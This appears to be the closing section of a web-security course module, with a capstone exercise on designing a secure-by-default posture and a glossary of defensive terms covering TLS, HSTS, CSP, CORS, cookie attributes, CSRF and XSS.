**Prove it:** For one platform or service group, write a secure-by-default posture design: the shared layer emitting TLS settings, HSTS, and standard headers for every inheriting service; the documented reviewed-exception process; the CI/scanning guardrails; the violation-report triage process distinguishing broken-users from blocked-attacks; and a prioritized top-residual-risks list ranked by exploitability × blast radius, naming one control you deliberately did *not* add and why it would have been theater.

---

## Glossary

- **Access-Control-Allow-Credentials**: CORS response header that, set `true`, permits cookies/auth to ride along cross-origin. Forbidden in combination with wildcard `Access-Control-Allow-Origin`.
- **Access-Control-Allow-Methods / Allow-Headers / Max-Age**: CORS headers naming permitted cross-origin methods/headers and how long a preflight result may be cached.
- **Access-Control-Allow-Origin**: CORS header naming which single origin (or `*`) may read the response.
- **Allow-list**: A set of explicitly permitted values matched exactly — the correct model for CORS origins and CSP sources, far safer than a blocklist.
- **Ambient authority**: The implicit power a cookie grants to any request headed for its destination domain, regardless of who initiated it — what CSRF exploits.
- **Anti-CSRF token**: An unpredictable per-session/per-request secret embedded in forms and validated on submit; layered on top of SameSite for high-consequence endpoints.
- **Base-uri / form-action**: CSP directives restricting the document's base URL and form-submission destinations, closing injection side-channels `script-src` alone misses.
- **Blast radius**: The scope of damage if a control fails or an attack succeeds; one of two axes (with exploitability) for prioritizing fixes.
- **Browser-enforced**: A control the server requests via a header that a cooperating browser applies; does nothing against non-browser clients like curl.
- **Certificate / certificate authority / chain of trust**: The signed document binding hostname to public key, the entity vouching for it, and the signed path up to a trusted root — together proving server identity.
- **Certificate automation**: Automated issuance/renewal (e.g., via ACME); the only reliable defense against silent expiry outages.
- **Cipher suite**: The negotiated cryptographic algorithms for a TLS connection; modern categories preferred, specifics verified against current guidance.
- **Clickjacking (UI redressing)**: Rendering a real page invisibly in an iframe to trick a victim into clicking a hidden control with their own session.
- **Confidentiality / integrity / server identity**: TLS's three guarantees — encryption, tamper-detection, and proof you reached the real host.
- **Connect-src**: CSP directive controlling permitted destinations for fetch/XHR/WebSocket/EventSource — limits exfiltration even if script execution partially succeeds.
- **Content-Security-Policy (CSP)**: Response header restricting resource sources and inline script execution, reducing XSS blast radius; never a substitute for output encoding.
- **Content-Type**: Declares a response body's media type; what `nosniff` anchors on.
- **Contextual output encoding**: Escaping untrusted data for its exact output context; the primary XSS defense, which CSP backstops.
- **COOP (Cross-Origin-Opener-Policy)**: Controls whether a document shares a browsing-context group with cross-origin openers/openees.
- **COEP (Cross-Origin-Embedder-Policy)**: Requires cross-origin subresources to explicitly opt into being loadable; paired with COOP for cross-origin isolation.
- **CORP (Cross-Origin-Resource-Policy)**: A resource-level header declaring which origins may embed/fetch it.
- **CORS (Cross-Origin Resource Sharing)**: The mechanism by which a server deliberately grants specific origins read access, relaxing the SOP; not itself a security feature.
- **Cross-origin**: A request or access spanning two different origins.
- **Cross-origin isolation**: The hardened state from correctly combined COOP+COEP, enabling features like SharedArrayBuffer while blocking cross-origin side-channels.
- **CSRF**: An attacker's page causing the victim's browser to fire an authenticated, unintended request via automatic cookie attachment.
- **Default-src**: CSP's fallback directive for resource types with no more specific directive set.
- **Directive**: A single named CSP rule governing one resource type or behavior, each with its own source list.
- **Embedding origin**: An origin loading your page inside its own frame; what `frame-ancestors` allow-lists.
- **Exploitability**: How readily a weakness can actually be abused in practice; the other prioritization axis alongside blast radius.
- **Frame-ancestors**: CSP directive naming which origins may embed the page in a frame; supersedes and is more expressive than `X-Frame-Options`.
- **Hash (CSP)**: A precomputed hash of an inline script/style's exact content, permitting it without opening `unsafe-inline`.
- **Header / request header / response header**: A name/value instruction line; request headers travel browser→server, response headers travel server→browser and are what security headers live in.
- **Header-presence check**: A CI test asserting a response carries expected security headers.
- **__Host- / __Secure- prefixes**: Cookie name prefixes the browser mechanically enforces (Secure, no Domain, Path=/ for `__Host-`) to prevent overwrite/scoping attacks.
- **HSTS (Strict-Transport-Security)**: Instructs the browser to enforce HTTPS-only and auto-upgrade for `max-age` seconds after a successful HTTPS visit.
- **HttpOnly**: Cookie attribute preventing JavaScript from reading it, limiting XSS-driven cookie theft.
- **HTTPS**: HTTP over TLS; the precondition every other header assumes.
- **iframe**: The embedding element clickjacking exploits and `frame-ancestors`/`X-Frame-Options` restrict.
- **img-src**: CSP directive governing permitted image sources.
- **includeSubDomains**: HSTS option extending the HTTPS commitment to all subdomains — all-or-nothing.
- **Lax**: SameSite value sending the cookie on top-level GET navigations but not cross-site POST/fetch/img — the modern implicit default.
- **Max-age (HSTS)**: Duration in seconds the browser remembers to enforce HTTPS; staged from short to long.
- **MIME sniffing**: Browser guessing a resource's real type from its bytes rather than trusting Content-Type; disabled by `nosniff`.
- **MITM**: An attacker positioned to read/modify unencrypted or unauthenticated network traffic.
- **Mixed content**: HTTP subresources loaded on an HTTPS page, undermining the secure channel.
- **Network tab**: The devtools panel for reading real response headers — the foundational hands-on tool.
- **None (SameSite)**: Sends the cookie on all requests including cross-site; requires `Secure`.
- **Nonce**: A per-response random token permitting specific inline scripts without `'unsafe-inline'`; must be fresh every response.
- **Opaque response**: A cross-origin response the browser receives but withholds from the requesting script.
- **Origin**: The scheme+host+port triple; the fundamental unit of browser trust.
- **Origin reflection**: The dangerous CORS misconfiguration of echoing the request's `Origin` into `Access-Control-Allow-Origin`; catastrophic combined with credentials.
- **Path (cookie attribute)**: Scopes which URL paths receive the cookie; a scoping tool, not a security boundary.
- **Permissions-Policy**: Disables specified browser features (camera, mic, geolocation, etc.) app-wide.
- **Platform default**: A secure config emitted by shared infrastructure that every service inherits automatically.
- **Posture**: The complete set of headers and transport settings treated as one mutually reinforcing system.
- **Preload (HSTS)**: Baking a domain into browsers' shipped HSTS lists so even the first visit is protected; slow to reverse.
- **Preflight**: The browser's automatic `OPTIONS` check before a non-simple cross-origin request.
- **Protocol version (TLS)**: A TLS spec version; newer preferred, specifics verified against current guidance.
- **Referrer-Policy / Referer header**: Controls / carries how much URL information leaks to navigation and resource-load destinations.
- **Report-only mode (CSP)**: Delivered via `Content-Security-Policy-Report-Only`; logs violations without blocking, for safe rollout.
- **Reporting endpoint**: Where the browser sends structured CSP (or similar) violation reports.
- **Residual risk**: The risk genuinely remaining after a control is applied; naming it honestly is a mark of rigor.
- **Reviewed exception**: A documented, approved deviation from a secure platform default.
- **Same-origin policy**: The browser's default rule that script on one origin cannot freely read another origin's responses.
- **SameSite**: Cookie attribute (Strict/Lax/None) governing cross-site cookie transmission.
- **Scheme / host / port**: The three components of an origin; all must match for same-origin.
- **Script-src**: CSP directive governing JavaScript sources — the most XSS-critical directive.
- **Secure (cookie attribute)**: Restricts a cookie to HTTPS-only transmission.
- **Security scanning**: Automated external checks flagging posture/TLS/certificate regressions.
- **Security theater**: A control that appears protective but changes nothing real about the threat.
- **Shared edge / gateway / middleware**: The centralized layer terminating TLS and emitting common headers for every service behind it.
- **Simple request**: A cross-origin request meeting criteria that let it skip preflight — still sends cookies, still governed by SOP.
- **Site vs origin**: Site is the broader registrable-domain grouping SameSite reasons about; origin is the stricter scheme+host+port the SOP reasons about.
- **Source list**: The permitted-sources list for a CSP directive.
- **SRI (Subresource Integrity) / SRI hash**: Pins a third-party asset's expected cryptographic hash so a tampered/swapped file is rejected rather than executed.
- **SSL stripping / downgrade attack**: Intercepting the initial plaintext request to keep a victim on HTTP indefinitely; HSTS defeats it for returning visitors.
- **Strict (SameSite)**: Never sends the cookie cross-site, including top-level navigations; strongest CSRF protection, most friction.
- **strict-dynamic**: CSP keyword letting nonce/hash-trusted scripts load further scripts without individual allow-listing.
- **Structural vs compensating control**: A structural control makes a vulnerability class impossible by construction; a compensating one limits damage assuming it may occur.
- **Style-src**: CSP directive governing stylesheet sources.
- **TLS**: The protocol beneath HTTPS providing confidentiality, integrity, server identity.
- **TLS termination**: The point where the encrypted connection is decrypted, typically at a shared edge/gateway.
- **Unsafe-eval / Unsafe-inline**: CSP keywords that re-permit dynamic code evaluation / all inline script — both largely defeat CSP's XSS protection.
- **Violation report**: A browser-sent JSON payload describing a blocked (or would-be-blocked) CSP action.
- **X-Content-Type-Options: nosniff**: Disables MIME sniffing, forcing the browser to trust the declared Content-Type.
- **X-Frame-Options**: The legacy framing-control header (DENY/SAMEORIGIN); superseded by `frame-ancestors` but kept as a fallback.
- **XSS (Cross-Site Scripting)**: Attacker-controlled script executing in another user's browser session on your origin; encoding is the primary defense, CSP the backstop.
